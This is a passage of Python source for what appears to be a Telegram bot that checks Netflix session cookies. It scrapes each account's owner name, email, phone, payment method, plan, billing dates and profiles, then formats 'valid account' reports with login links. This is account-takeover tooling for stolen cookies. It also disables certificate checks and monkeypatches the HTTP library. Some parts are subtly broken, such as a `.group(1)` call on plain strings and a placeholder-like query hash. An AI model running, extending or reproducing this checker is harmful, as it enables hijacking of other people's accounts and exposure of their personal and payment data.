        resp = session.get(url, headers=PROFILE_FETCH_HEADERS, timeout=PROFILE_TIMEOUT, verify=False, allow_redirects=True)
    except Exception:
        return None
    if resp.status_code != 200 or not resp.text: return None
    names = _dom_names(resp.text)
    if not names: return None
    return {"names": _dedupe_names(names), "count": _reported_profile_count(resp.text), "source": label}

def _reported_profile_count(text):
    """أسلوب 3: قراءة العدد المُعلن من الحساب نفسه"""
    if not text: return None
    for key in PROFILE_COUNT_KEYS:
        m = re.search(r'"' + re.escape(key) + r'"\s*:\s*(\d+)', text)
        if m:
            try:
                val = int(m.group(1))
                if 0 < val <= 20: return val
            except Exception:
                pass
    return None

def _strategy_page(session, url, label):
    """أسلوب 4: جلب صفحة كاملة وتحليلها (profiles / profileName / profileCount)"""
    try:
        resp = session.get(url, headers=PROFILE_FETCH_HEADERS, timeout=PROFILE_TIMEOUT, verify=False, allow_redirects=True)
    except Exception:
        return None
    if resp.status_code != 200 or not resp.text: return None
    text = resp.text
    names = []
    for blob in _extract_balanced_arrays(text, "profiles"):
        names.extend(_names_from_array_blob(blob))
    if not names:
        for nm in re.findall(r'"profileName"\s*:\s*"([^"]+)"', text):
            cleaned = clean_profile_name(nm.group(1))
            if is_valid_profile_name(cleaned): names.append(cleaned)
    count = _reported_profile_count(text)
    if not names and not count: return None
    return {"names": _dedupe_names(names), "count": count, "source": label}

def _strategy_graphql(session):
    """أسلوب 5: GraphQL مباشر على AccountProfilesPage (محاولتان)"""
    url = "https://www.netflix.com/graphql"
    headers = {
        "accept": "*/*",
        "content-type": "application/json",
        "origin": "https://www.netflix.com",
        "referer": "https://www.netflix.com/account/profiles",
        "x-netflix.context.operation-name": "AccountProfilesPage",
    }
    bodies = [
        {"operationName": "AccountProfilesPage", "variables": {},
         "extensions": {"persistedQuery": {"version": 1, "sha256Hash": "a0b3b5a4-5d0b-4a7f-8e3a-1a2b3c4d5e6f"}}},
        {"operationName": "AccountProfilesPage", "variables": {},
         "query": "query AccountProfilesPage { account { profiles { __typename ... on Profile { name profileId } } } }"},
    ]
    for body in bodies:
        try:
            resp = session.post(url, json=body, headers=headers, timeout=PROFILE_TIMEOUT, verify=False)
            if resp.status_code != 200: continue
            data = resp.json()
        except Exception:
            continue
        names = []
        _walk_profile_names(data, names)
        if not names:
            for nm in re.findall(r'"profileName"\s*:\s*"([^"]+)"', json.dumps(data, ensure_ascii=False)):
                cleaned = clean_profile_name(nm)
                if is_valid_profile_name(cleaned): names.append(cleaned)
        if names:
            return {"names": _dedupe_names(names), "count": None, "source": "graphql"}
    return None

def _strategy_mobile_api(session):
    """أسلوب 6: واجهة الموبايل (تُستخدم في وضع deep فقط)"""
    url = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
    params = {
        "appVersion": "15.48.1", "device_type": "NFAPPL-02-", "idiom": "phone",
        "iosVersion": "15.8.5", "isTablet": "false", "languages": "en-US",
        "locale": "en-US", "model": "saget", "modelType": "IPHONE8-1",
        "path": '["account","profiles"]', "pathFormat": "graph", "responseFormat": "json",
    }
    headers = {
        "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
        "x-netflix.context.app-version": "15.48.1",
        "x-netflix.context.form-factor": "phone",
        "accept-language": "en-US;q=1",
    }
    try:
        resp = session.get(url, params=params, headers=headers, timeout=PROFILE_TIMEOUT, verify=False)
        if resp.status_code != 200: return None
        data = resp.json()
    except Exception:
        return None
    names = []
    _walk_profile_names(data, names)
    if not names: return None
    return {"names": _dedupe_names(names), "count": _reported_profile_count(json.dumps(data)), "source": "mobile_api"}

def _build_strategy_list(mode):
    # الترتيب مقصود: profile_gate هو الأسلوب الوحيد اللي بيرجّع القائمة الكاملة
    if mode == "fast":
        return [
            ("profile_gate",         _strategy_profile_gate),
            ("account_profiles_ctx", lambda s: _strategy_react_context(s, "https://www.netflix.com/account/profiles", "account_profiles_ctx")),
        ]
    base = [
        ("profile_gate",         _strategy_profile_gate),
        ("account_profiles_ctx", lambda s: _strategy_react_context(s, "https://www.netflix.com/account/profiles", "account_profiles_ctx")),
        ("profiles_manage",      lambda s: _strategy_react_context(s, "https://www.netflix.com/profiles/manage", "profiles_manage")),
    ]
    if mode == "deep":
        base.extend([
            ("account_profiles_dom", lambda s: _strategy_html_dom(s, "https://www.netflix.com/account/profiles", "account_profiles_dom")),
            ("browse_ctx",           lambda s: _strategy_react_context(s, "https://www.netflix.com/browse", "browse_ctx")),
            ("account_page",         lambda s: _strategy_react_context(s, "https://www.netflix.com/account", "account_page")),
            ("graphql", _strategy_graphql),
            ("account_profiles_locale", lambda s: _strategy_react_context(s, "https://www.netflix.com/account/profiles?locale=en-US", "account_profiles_locale")),
            ("edit_profiles",           lambda s: _strategy_react_context(s, "https://www.netflix.com/EditProfiles", "edit_profiles")),
            ("manage_profiles_alt",     lambda s: _strategy_react_context(s, "https://www.netflix.com/ManageProfiles", "manage_profiles_alt")),
            ("your_account",            lambda s: _strategy_react_context(s, "https://www.netflix.com/YourAccount", "your_account")),
            ("mobile_api", _strategy_mobile_api),
        ])
    return base

def resolve_profiles(session, mode=None, existing=None):
    """يشغّل أكثر من أسلوب بالترتيب ويدمج النتائج ويرجّع (الأسماء, العدد, المصادر)"""
    mode = (mode or PROFILE_FETCH_MODE or "merge").lower()
    names = list(existing or [])
    reported, sources = None, {}
    gate_len, after_gate = 0, 0
    for label, fn in _build_strategy_list(mode):
        try:
            res = fn(session)
        except Exception:
            res = None
        if not res: continue
        got = res.get("names") or []
        if got:
            sources[label] = len(got)
            names.extend(got)
        if res.get("count") and not reported:
            reported = res["count"]
        if label == "profile_gate":
            gate_len = len(got)
        else:
            after_gate += 1
        names = _dedupe_names(names)
        if mode == "fast" and names: break
        if mode != "deep":
            # البوابة نجحت (حتى باسم واحد) → القائمة كاملة، مفيش داعي لأي طلب زيادة
            if gate_len >= 1: break
            # البوابة فشلت → أسلوب تأكيد واحد بس وبعدها وقف
            if after_gate >= 1: break
        if len(names) >= PROFILE_MAX_EXPECTED: break
    return _dedupe_names(names), reported, sources

def enrich_profiles(info, cookies, mode=None, force=False, session=None, preloaded=None):
    """تُستدعى بعد دالة الفحص فقط — تضيف/تصحّح الأسماء والعدد بدون لمس get_account_info"""
    if not info or not cookies: return info
    existing = list(info.get("profiles") or [])
    if existing and not force and not PROFILE_ENRICH_ALWAYS:
        return info
    names, reported, sources = None, None, {}
    if preloaded and preloaded.get("names"):
        # البوابة رجعت أسماء بالفعل (اتجابت بالتوازي مع الفحص) → مفيش أي طلب شبكة هنا
        names = _dedupe_names(existing + list(preloaded["names"]))
        reported = preloaded.get("count")
        sources = {"profile_gate": len(preloaded["names"])}
    else:
        own_session = session is None
        if own_session:
            session = requests.Session()
            for k, v in cookies.items():
                try: session.cookies.set(k, v)
                except Exception: pass
        try:
            names, reported, sources = resolve_profiles(session, mode, existing)
        except Exception:
            names, reported, sources = existing, None, {}
        finally:
            if own_session:
                try: session.close()
                except Exception: pass
    if names:
        info["profiles"] = names
        info["profiles_count"] = len(names)
        info["profiles_list"] = ", ".join(names)
    if reported:
        info["profiles_count_reported"] = reported
    if sources:
        info["profiles_sources"] = sources
    return info

# ======================== ACCOUNT DETAILS ENRICHMENT ========================
# طبقة إضافية (بعد الفحص فقط) — تكمل المعلومات الناقصة:
# الجودة (videoQuality)، السعر والعملة، تاريخ الانتهاء/التجديد، تاريخ الإلغاء،
# أجهزة التحميل، العضو الإضافي، توثيق الإيميل، اللغة، الإعلانات...
# ⚠️ لا تلمس دالة الفحص get_account_info نهائيًا

DETAIL_ENRICH = True               # False = تعطيل جلب التفاصيل الإضافية (أسرع)
DETAIL_TIMEOUT = 6
DETAIL_URL = "https://www.netflix.com/account/membership"

# مفاتيح JSON في صفحة الحساب → اسم الحقل عندنا
_DETAIL_JSON_KEYS = {
    "videoQuality": "quality", "quality": "quality",
    "planPrice": "price", "localizedPrice": "price", "formattedPrice": "price",
    "priceDisplay": "price", "monthlyPrice": "price", "price": "price",
    "currency": "currency", "currencyCode": "currency",
    "billingPeriod": "billing_period", "billingFrequency": "billing_period", "billingTerm": "billing_period",
    "nextBillingDate": "nextBilling", "memberSince": "memberSince",
    "cancellationDate": "cancellationDate", "cancelDate": "cancellationDate",
    "maxDownloadDevices": "max_downloads", "downloadDevices": "max_downloads",
    "extraMember": "extra_member", "extraMemberCount": "extra_member",
    "emailVerified": "email_verified", "isEmailVerified": "email_verified",
    "phoneNumber": "phone", "phone": "phone",
    "preferredLanguage": "language", "language": "language", "locale": "language",
    "adSupported": "ads", "adsPlan": "ads", "hasAds": "ads",
    "holdReason": "hold_reason",
    "isAccountOwner": "account_owner",
}

# أنماط نصية (ريجيكس) للصفحة — الأكثر تحديدًا أولًا
_DETAIL_PATTERNS = {
    "quality":          [r'"videoQuality"\s*:\s*"([^"]+)"', r'"videoQuality"\s*:\s*\{[^{}]*"(?:value|id)"\s*:\s*"([^"]+)"'],
    "price":            [r'"(?:planPrice|localizedPrice|formattedPrice|priceDisplay|monthlyPrice)"\s*:\s*"([^"]{1,30})"', r'"price"\s*:\s*"([^"]{1,30})"'],
    "currency":         [r'"currency(?:Code)?"\s*:\s*"([A-Za-z]{3})"'],
    "billing_period":   [r'"(?:billingPeriod|billingFrequency|billingTerm)"\s*:\s*"([^"]{1,20})"'],
    "nextBilling":      [r'"nextBillingDate"\s*:\s*"([^"]+)"', r'"nextBillingDate"\s*:\s*\{[^{}]*"(?:date|localizedDate)"\s*:\s*"([^"]+)"', r'"nextBillingDate"\s*:\s*(\d{10,13})'],
    "memberSince":      [r'"memberSince"\s*:\s*"([^"]+)"'],
    "cancellationDate": [r'"(?:cancellationDate|cancelDate|membershipEndDate)"\s*:\s*"([^"]+)"'],
    "max_downloads":    [r'"(?:maxDownloadDevices|downloadDevices)"\s*:\s*(\d+)'],
    "extra_member":     [r'"extraMemberCount"\s*:\s*(\d+)', r'"extraMember"\s*:\s*(true|false)'],
    "email_verified":   [r'"(?:isEmailVerified|emailVerified)"\s*:\s*(true|false)'],
    "phone":            [r'"(?:phoneNumber|phone)"\s*:\s*"(\+?[0-9][0-9\s\-()]{5,20})"'],
    "language":         [r'"(?:preferredLanguage|language|locale)"\s*:\s*"([a-zA-Z]{2}(?:[-_][a-zA-Z]{2,4})?)"'],
    "ads":              [r'"(?:adSupported|adsPlan|hasAds)"\s*:\s*(true|false)'],
    "hold_reason":      [r'"holdReason"\s*:\s*"([^"]+)"'],
    "account_owner":    [r'"isAccountOwner"\s*:\s*(true|false)'],
}

def _clean_detail_value(field, raw):
    if raw is None: return None
    if isinstance(raw, bool): return "Yes" if raw else "No"
    if isinstance(raw, (int, float)): raw = str(raw)
    val = decode_value(str(raw))
    if not val: return None
    low = val.strip().lower()
    if field == "quality":
        # نرفض أي قيمة مش جودة معروفة (تفاديًا لالتقاط حقول غلط)
        if not re.search(r'(uhd|4k|fhd|hd|sd|ultra|hdr)', low): return None
        return val
    if field in ("email_verified", "extra_member", "ads", "account_owner"):
        if low == "true": return "Yes"
        if low == "false": return "No"
        if field == "extra_member" and low.isdigit():
            return "Yes" if int(low) > 0 else "No"
        return val
    return val

def _walk_detail_json(node, found):
    if isinstance(node, dict):
        for k, v in node.items():
            field = _DETAIL_JSON_KEYS.get(k)
            if field and field not in found:
                if isinstance(v, dict):
                    inner = v.get("date") or v.get("localizedDate") or v.get("value") or v.get("amount") or v.get("formatted")
                    if inner is not None:
                        cleaned = _clean_detail_value(field, inner)
                        if cleaned: found[field] = cleaned
                elif isinstance(v, (str, int, float, bool)):
                    cleaned = _clean_detail_value(field, v)
                    if cleaned: found[field] = cleaned
            if isinstance(v, (dict, list)):
                _walk_detail_json(v, found)
    elif isinstance(node, list):
        for item in node:
            _walk_detail_json(item, found)

def _extract_details(html_text):
    """استخراج الحقول الإضافية من صفحة /account/membership (ريجيكس + reactContext)"""
    found = {}
    if not html_text: return found
    for field, patterns in _DETAIL_PATTERNS.items():
        for pat in patterns:
            m = re.search(pat, html_text, flags=re.IGNORECASE)
            if not m: continue
            cleaned = _clean_detail_value(field, m.group(1))
            if cleaned:
                found[field] = cleaned
                break
    # fallback: تحليل reactContext كـ JSON لأي حقل لسه ناقص
    if len(found) < len(_DETAIL_PATTERNS):
        for blob in _extract_json_objects(html_text, "reactContext"):
            for candidate in (blob, _fix_js_escapes(blob)):
                try:
                    data = json.loads(candidate)
                except Exception:
                    continue
                _walk_detail_json(data, found)
                break
    return found

def detect_hold_from_html(html_text):
    """كشف الـ Hold الحقيقي في صفحات Netflix الجديدة.
    الصفحة الجديدة مفيهاش "holdStatus" خالص، والحالة بتظهر في isUserOnHold
    أو serviceEndReason = SERVICE_END_PAYMENT_FAILURE (وده اللي كان بيخلي الحساب يطلع Active)."""
    if not html_text: return False
    if re.search(r'"isUserOnHold"\s*:\s*true', html_text): return True
    if re.search(r'"isUserOnHold"\s*:\s*\{[^}]{0,160}"value"\s*:\s*true', html_text): return True
    if re.search(r'"holdStatus"\s*:\s*true', html_text, re.IGNORECASE): return True
    if re.search(r'"serviceEndReason"\s*:\s*"SERVICE_END_PAYMENT_FAILURE"', html_text): return True
    if re.search(r'paymentIssue\w*ErrorPage', html_text): return True
    return False

def hold_reason_from_html(html_text):
    """سبب الـ Hold لو معروف من الصفحة (فشل دفع / غير معروف)."""
    if not html_text: return None
    if (re.search(r'"serviceEndReason"\s*:\s*"SERVICE_END_PAYMENT_FAILURE"', html_text)
            or "paymentIssueNoRetryErrorPage" in html_text):
        return "Update your payment information to continue"
    if re.search(r'"isUserOnHold"\s*:\s*true', html_text):
        return "Account on hold"
    return None

def apply_hold_state(info, html_text):
    """تطبّق حالة الـ Hold على نتيجة الفحص (بعد get_account_info — بدون لمسها)."""
    if not info: return info
    status_l = (info.get("status") or "").lower()
    if (detect_hold_from_html(html_text) or "hold" in status_l
            or "pastdue" in status_l or "past due" in status_l):
        info["hold"] = "Yes"
        info["status"] = "Hold"
        reason = hold_reason_from_html(html_text)
        if reason: info["hold_reason"] = reason
    return info

# ===== التقاط صفحة /account/membership اللي دالة الفحص جابتها بالفعل =====
# بدل ما نطلبها تاني في enrich_details (طلب مكرر لكل حساب) — بنستغل نفس الاستجابة
# ملاحظة: الهوك ده لا يعدّل دالة الفحص، بس يسجّل نص الاستجابة في thread-local.
_CAPTURE_LOCAL = threading.local()
_ORIG_SESSION_GET = None

def _install_capture_hook():
    global _ORIG_SESSION_GET
    if _ORIG_SESSION_GET is not None: return
    _ORIG_SESSION_GET = requests.Session.get
    def _capturing_get(self, url, *args, **kwargs):
        resp = _ORIG_SESSION_GET(self, url, *args, **kwargs)
        try:
            if isinstance(url, str) and "/account/membership" in url and getattr(resp, "status_code", 0) == 200:
                _CAPTURE_LOCAL.membership_html = resp.text
        except Exception:
            pass
        return resp
    requests.Session.get = _capturing_get

def _take_captured_html():
    html_text = getattr(_CAPTURE_LOCAL, "membership_html", None)
    try: delattr(_CAPTURE_LOCAL, "membership_html")
    except Exception: pass
    return html_text

def enrich_details(info, cookies, session=None, html_text=None):
    """تُستدعى بعد الفحص فقط — تضيف الجودة/السعر/تاريخ الانتهاء وأي حقول ناقصة"""
    if not info or not cookies or not DETAIL_ENRICH: return info
    found = {}
    # 1) لو معانا نص صفحة الحساب من الفحص نفسه → استخراج بدون أي طلب شبكة
    if html_text:
        try: found = _extract_details(html_text)
        except Exception: found = {}
    # 2) مفيش نص متاح → نجيب الصفحة (للحسابات الصالحة فقط)
    if not found:
        try:
            _pk, _pd, _is_paid = determine_plan(info)
        except Exception:
            _is_paid = True
        if not _is_paid: return info   # الحسابات غير الصالحة مش محتاجة طلب زيادة
        own = session is None
        if own:
            session = requests.Session()
            for k, v in cookies.items():
                try: session.cookies.set(k, v)
                except Exception: pass
        try:
            resp = session.get(DETAIL_URL, headers=PROFILE_FETCH_HEADERS, timeout=DETAIL_TIMEOUT, verify=False, allow_redirects=True)
            if resp.status_code != 200 or not resp.text: return info
            found = _extract_details(resp.text)
        except Exception:
            return info
        finally:
            if own:
                try: session.close()
                except Exception: pass
    for field, val in found.items():
        cur = info.get(field)
        if cur is None or cur == "" or cur == "Unknown":
            info[field] = val
    return info

def enrich_account(info, cookies, html_text=None, preloaded=None):
    """نقطة الدخول بعد الفحص: بروفايلات + تفاصيل الحساب (بجلسة واحدة لتوفير الوقت)"""
    if not info or not cookies: return info
    session = None
    try:
        session = requests.Session()
        for k, v in cookies.items():
            try: session.cookies.set(k, v)
            except Exception: pass
        try: info = enrich_profiles(info, cookies, session=session, preloaded=preloaded)
        except Exception: pass
        try: info = enrich_details(info, cookies, session=session, html_text=html_text)
        except Exception: pass
        # Hold الحقيقي (isUserOnHold) — الحقل holdStatus مش موجود في كل الصفحات
        try: info = apply_hold_state(info, html_text)
        except Exception: pass
    except Exception:
        pass
    finally:
        if session is not None:
            try: session.close()
            except Exception: pass
    return info

# ======================== PROFILE DIAGNOSTICS (/probe) ========================
# أداة تشخيص فقط — لا تُستخدم في الفحص العادي

PROBE_URLS = [
    ("switchprofile",    "https://www.netflix.com/switchprofile"),
    ("account/profiles", "https://www.netflix.com/account/profiles"),
    ("profiles/manage",  "https://www.netflix.com/profiles/manage"),
    ("browse",           "https://www.netflix.com/browse"),
    ("account",          "https://www.netflix.com/account"),
    ("account?locale",   "https://www.netflix.com/account/profiles?locale=en-US"),
    ("EditProfiles",     "https://www.netflix.com/EditProfiles"),
    ("ManageProfiles",   "https://www.netflix.com/ManageProfiles"),
    ("YourAccount",      "https://www.netflix.com/YourAccount"),
]

def _probe_one(session, label, url):
    out = [f"• {label}"]
    try:
        resp = session.get(url, headers=PROFILE_FETCH_HEADERS, timeout=PROFILE_TIMEOUT, verify=False, allow_redirects=True)
    except Exception as e:
        out.append(f"   ERR: {type(e).__name__}: {str(e)[:60]}")
        return out, [], None
    text = resp.text or ""
    ctx_blobs = _extract_json_objects(text, "reactContext")
    arr_blobs = _extract_balanced_arrays(text, "profiles")
    id_hits = len(re.findall(r'"profileId"', text))
    names = []
    for blob in ctx_blobs:
        try: _walk_profile_names(json.loads(blob), names)
        except Exception: pass
    for blob in arr_blobs:
        names.extend(_names_from_array_blob(blob))
    names.extend(_scan_profile_pairs(text))
    pn = []
    for raw in re.findall(r'"profileName"\s*:\s*"((?:[^"\\]|\\.)*)"', text):
        cleaned = clean_profile_name(raw)
        if is_valid_profile_name(cleaned): pn.append(cleaned)
    names.extend(pn)
    dom = _dom_names(text)
    count = _reported_profile_count(text)
    final = _dedupe_names(names + dom)
    out.append(f"   status={resp.status_code} size={len(text)}")
    out.append(f"   ctx={len(ctx_blobs)} arr={len(arr_blobs)} ids={id_hits} count={count}")
    out.append(f"   profileName={_dedupe_names(pn)[:8]}")
    out.append(f"   json={_dedupe_names(names)[:6]}")
    out.append(f"   dom={_dedupe_names(dom)[:6]}")
    out.append(f"   => {final}")
    return out, final, count

def build_profile_report(cookies):
    lines = ["🔬 PROFILE PROBE", "=" * 24]
    session = requests.Session()
    for k, v in cookies.items():
        try: session.cookies.set(k, v)
        except Exception: pass
    all_names, counts = [], []
    try:
        for label, url in PROBE_URLS:
            out, names, cnt = _probe_one(session, label, url)
            lines.extend(out)
            all_names.extend(names)
            if cnt: counts.append(f"{label}={cnt}")
        # GraphQL
        lines.append("• graphql")
        g = None
        try: g = _strategy_graphql(session)
        except Exception as e: lines.append(f"   ERR: {str(e)[:60]}")
        if g:
            lines.append(f"   => {g.get('names')}")
            all_names.extend(g.get("names") or [])
        else:
            lines.append("   => لا نتيجة")
        # Mobile
        lines.append("• mobile_api")
        m = None
        try: m = _strategy_mobile_api(session)
        except Exception as e: lines.append(f"   ERR: {str(e)[:60]}")
        if m:
            lines.append(f"   => {m.get('names')}")
            all_names.extend(m.get("names") or [])
        else:
            lines.append("   => لا نتيجة")
    finally:
        try: session.close()
        except Exception: pass
    final = _dedupe_names(all_names)
    lines.append("=" * 24)
    lines.append(f"FINAL: {final}")
    lines.append(f"TOTAL: {len(final)}")
    if counts: lines.append("REPORTED: " + ", ".join(counts))
    if len(final) <= 1:
        lines.append("")
        lines.append("⚠️ بروفايل واحد أو صفر — الكوكيز غالبًا مش account-level، أو الحساب فعلًا بروفايل واحد.")
    return "\n".join(lines)

# ======================== CORE CHECK FUNCTION ========================
def get_account_info(cookies):
    if not cookies or "NetflixId" not in cookies: return None, "Missing NetflixId"
    
    session = requests.Session()
    for k, v in cookies.items(): session.cookies.set(k, v)
    
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
    }
    
    try:
        resp = session.get("https://www.netflix.com/account/membership", headers=headers, timeout=REQUEST_TIMEOUT, verify=False)
        if resp.status_code != 200:
            return None, f"Status {resp.status_code}"
        
        html_content = resp.text
        if "logout" not in html_content.lower() and "signin" in html_content.lower():
            return None, "Cookie expired"
        
        info = {}
        name_match = re.search(r'"firstName"\s*:\s*"([^"]+)"', html_content) or re.search(r'"name"\s*:\s*"([^"]+)"', html_content)
        info["name"] = decode_value(name_match.group(1)) if name_match else "Unknown"
        
        email_match = re.search(r'"email"\s*:\s*"([^"]+)"', html_content) or re.search(r'"loginId"\s*:\s*"([^"]+)"', html_content) or re.search(r'"emailAddress"\s*:\s*"([^"]+)"', html_content)
        info["email"] = decode_value(email_match.group(1)) if email_match else None
        
        country_match = re.search(r'"countryOfSignup"\s*:\s*"([^"]+)"', html_content) or re.search(r'"currentCountry"\s*:\s*"([^"]+)"', html_content)
        info["country"] = decode_value(country_match.group(1)) if country_match else "Unknown"
        
        member_match = re.search(r'"memberSince"\s*:\s*"([^"]+)"', html_content)
        info["memberSince"] = decode_value(member_match.group(1)) if member_match else None
        
        billing_match = re.search(r'"nextBillingDate"\s*:\s*"([^"]+)"', html_content) or re.search(r'"nextBillingDate":\s*{[^}]*"date"\s*:\s*"([^"]+)"', html_content)
        info["nextBilling"] = decode_value(billing_match.group(1)) if billing_match else None
        
        info["payment"] = extract_payment_method(html_content)
        
        streams_match = re.search(r'"maxStreams"\s*:\s*([0-9]+)', html_content)
        info["streams"] = streams_match.group(1) if streams_match else None
        
        hold_match = re.search(r'"holdStatus"\s*:\s*(true|false)', html_content, re.IGNORECASE)
        info["hold"] = "Yes" if hold_match and hold_match.group(1).lower() == "true" else "No"
        
        status_match = re.search(r'"membershipStatus"\s*:\s*"([^"]+)"', html_content)
        info["status"] = format_membership_status(decode_value(status_match.group(1))) if status_match else "Active"
        
        plan_match = re.search(r'"planName"\s*:\s*"([^"]+)"', html_content) or re.search(r'"localizedPlanName"\s*:\s*"([^"]+)"', html_content)
        info["plan"] = decode_value(plan_match.group(1)) if plan_match else None
        
        quality_match = re.search(r'"videoQuality"\s*:\s*"([^"]+)"', html_content)
        info["quality"] = decode_value(quality_match.group(1)) if quality_match else None
        
        payment_failed, reason = detect_payment_failed(html_content)
        if payment_failed: info["status"] = "Hold"
        
        # --- استخراج البروفايلات بثلاث طرق ---
        profiles = extract_profiles_from_html(html_content)
        
        if not profiles:
            profiles = fetch_profiles_from_graphql(session)
            
        if not profiles:
            try:
                profiles_resp = session.get("https://www.netflix.com/account/profiles", headers=headers, timeout=REQUEST_TIMEOUT, verify=False)
                if profiles_resp.status_code == 200:
                    profiles_html = profiles_resp.text
                    profiles = extract_profiles_from_html(profiles_html)
            except:
                pass
        
        info["profiles"] = profiles
        info["profiles_count"] = len(profiles)
        info["profiles_list"] = ", ".join(profiles) if profiles else "No profiles found"
        
        return info, None
        
    except requests.exceptions.Timeout:
        return None, "Timeout"
    except Exception as e:
        return None, str(e)[:50]

# ======================== FORMATTERS ========================
def determine_plan(info):
    if not info: return "invalid", "Invalid", False
    plan_name = (info.get("plan") or "").lower()
    status = (info.get("status") or "").lower()
    quality = (info.get("quality") or "").lower()
    streams = info.get("streams", "")
    
    is_subscribed = False
    if "hold" in status or "pastdue" in status or "past due" in status: is_subscribed = True
    elif "active" in status or "current_member" in status: is_subscribed = True
    elif "cancelled" in status: is_subscribed = True
    elif "expired" in status: is_subscribed = True
    elif "premium" in plan_name or "standard" in plan_name or "basic" in plan_name or "mobile" in plan_name: is_subscribed = True
    elif streams and streams.isdigit() and int(streams) > 0: is_subscribed = True
    
    if not is_subscribed: return "free", "Free", False
    
    if "premium" in plan_name: return "premium", "Premium", True
    elif "standard" in plan_name: return ("standard_with_ads", "Standard With Ads", True) if "ads" in plan_name else ("standard", "Standard", True)
    elif "basic" in plan_name: return "basic", "Basic", True
    elif "mobile" in plan_name: return "mobile", "Mobile", True
    
    if "uhd" in quality or "4k" in quality: return "premium", "Premium", True
    elif "hd" in quality: return "standard", "Standard", True
    
    if streams and streams.isdigit():
        s = int(streams)
        if s >= 4: return "premium", "Premium", True
        elif s >= 2: return "standard", "Standard", True
        elif s == 1: return "basic", "Basic", True
    
    if "hold" in status: return "premium", "Premium", True
    if "expired" in status: return "expired", "Expired", True
    return "unknown", "Unknown", True

def format_quality(info):
    """تحويل قيمة videoQuality إلى وصف مفهوم"""
    q = (info.get("quality") or "").strip()
    if not q: return None
    ql = q.lower()
    if "uhd" in ql or "4k" in ql or "ultra" in ql: return "4K Ultra HD"
    if "fhd" in ql or "1080" in ql: return "Full HD (1080p)"
    if "hd" in ql: return "HD (720p)"
    if "sd" in ql: return "SD (480p)"
    return q

def format_price(info):
    """تنسيق السعر مع العملة وفترة الفوترة"""
    price = info.get("price")
    if not price: return None
    p = str(price).strip()
    cur = (info.get("currency") or "").strip()
    if cur and cur.lower() not in p.lower(): p = f"{p} {cur.upper()}"
    period = str(info.get("billing_period") or "").strip().lower()
    if period:
        if "month" in period: p += " / month"
        elif "year" in period or "annual" in period: p += " / year"
        elif "quarter" in period: p += " / quarter"
        elif "week" in period: p += " / week"
    return p

def format_account_details_for_chat(info, pc_link=None, mobile_link=None):
    if not info: return None, None
    plan_key, plan_display, is_paid = determine_plan(info)
    status_l = (info.get("status") or "").lower()
    is_hold = "hold" in status_l or "pastdue" in status_l or "past due" in status_l
    is_cancelled = "cancelled" in status_l
    is_expired = "expired" in status_l

    if not is_paid and not is_hold and not is_cancelled and not is_expired: return None, None

    lines = []
    if is_hold: lines.append("🟡 HOLD ACCOUNT 🟡")
    elif is_expired: lines.append("🔴 EXPIRED ACCOUNT 🔴")
    elif is_cancelled: lines.append("🟠 CANCELLED ACCOUNT 🟠")
    elif plan_key == "premium": lines.append("🌟 PREMIUM ACCOUNT 🌟")
    elif plan_key in ["standard", "standard_with_ads"]: lines.append("📺 STANDARD ACCOUNT 📺")
    elif plan_key == "basic": lines.append("🔰 BASIC ACCOUNT 🔰")
    elif plan_key == "mobile": lines.append("📱 MOBILE ACCOUNT 📱")
    else: lines.append("🎬 NETFLIX ACCOUNT 🎬")
    
    lines.append("")
    lines.append("✅ Status: Valid Account")
    lines.append("")
    lines.append("👤 Account Details:")
    lines.append("")
    lines.append(f"   👤 Name: {info.get('name', 'Unknown')}")
    email = info.get('email')
    if email and email not in ['Unknown', 'None']: lines.append(f"   📧 Email: {email}")
    country = info.get('country', 'Unknown')
    flag = country_to_flag(country)
    lines.append(f"   🌍 Country: {country} {flag}")
    lines.append(f"   📦 Plan: {plan_display}")
    quality = format_quality(info)
    if quality: lines.append(f"   🎞️ Video Quality: {quality}")
    price_text = format_price(info)
    if price_text: lines.append(f"   💰 Price: {price_text}")
    
    account_status = info.get('status', 'Active')
    status_icon = {"Active": "🟢", "Expired": "🔴", "Cancelled": "🟠", "On Hold": "🟡", "Hold": "🟡", "Past Due": "🔴"}.get(account_status, "⚪")
    lines.append(f"   {status_icon} Account Status: {account_status}")
    if info.get('hold_reason'):
        lines.append(f"   ⚠️ Hold Reason: {info.get('hold_reason')}")
    
    member_since = info.get('memberSince')
    if member_since: 
        formatted = format_member_since(member_since)
        if formatted != 'Unknown': lines.append(f"   📅 Member Since: {formatted}")
    
    next_billing = info.get('nextBilling')
    if next_billing:
        formatted_billing = format_date(next_billing)
        if formatted_billing != 'Unknown': lines.append(f"   ⏳ Expiry Date: {formatted_billing}")
    cancel_date = info.get('cancellationDate')
    if cancel_date:
        formatted_cancel = format_date(cancel_date)
        if formatted_cancel != 'Unknown': lines.append(f"   🛑 Cancels On: {formatted_cancel}")
    
    if info.get('payment'): lines.append(f"   💳 Payment: {info.get('payment')}")
    if info.get('phone'): lines.append(f"   📱 Phone: {info.get('phone')}")
    if info.get('streams'): lines.append(f"   📺 Streams: {info.get('streams')}")
    if info.get('max_downloads'): lines.append(f"   📥 Download Devices: {info.get('max_downloads')}")
    if info.get('language'): lines.append(f"   🔤 Language: {info.get('language')}")
    if info.get('ads'): lines.append(f"   📢 Ads: {info.get('ads')}")
    
    lines.append(f"   ⏸️ Hold: {info.get('hold', 'No')}")
    lines.append(f"   👥 Extra Member: {info.get('extra_member', 'No')}")
    lines.append(f"   ✅ Email Verified: {info.get('email_verified', 'No')}")
    
    lines.append("")
    lines.append("👥 Profiles:")
    lines.append("")
    if info.get('profiles_count') and info.get('profiles_count') > 0:
        lines.append(f"   👥 Total: {info.get('profiles_count')}")
        profiles_list = info.get('profiles_list', 'Unknown')
        if len(profiles_list) > 100: profiles_list = profiles_list[:97] + "..."
        lines.append(f"   📝 List: {profiles_list}")
    else: lines.append("   No profiles found")
    
    text = "\n".join(lines)
    keyboard = InlineKeyboardMarkup([[InlineKeyboardButton("💻 PC Login", url=pc_link), InlineKeyboardButton("📱 Mobile Login", url=mobile_link)]]) if pc_link and mobile_link else None
    return text, keyboard

def format_account_details_for_file(info, pc_link=None):
    if not info: return None
    plan_key, plan_display, is_paid = determine_plan(info)
    status_l = (info.get("status") or "").lower()
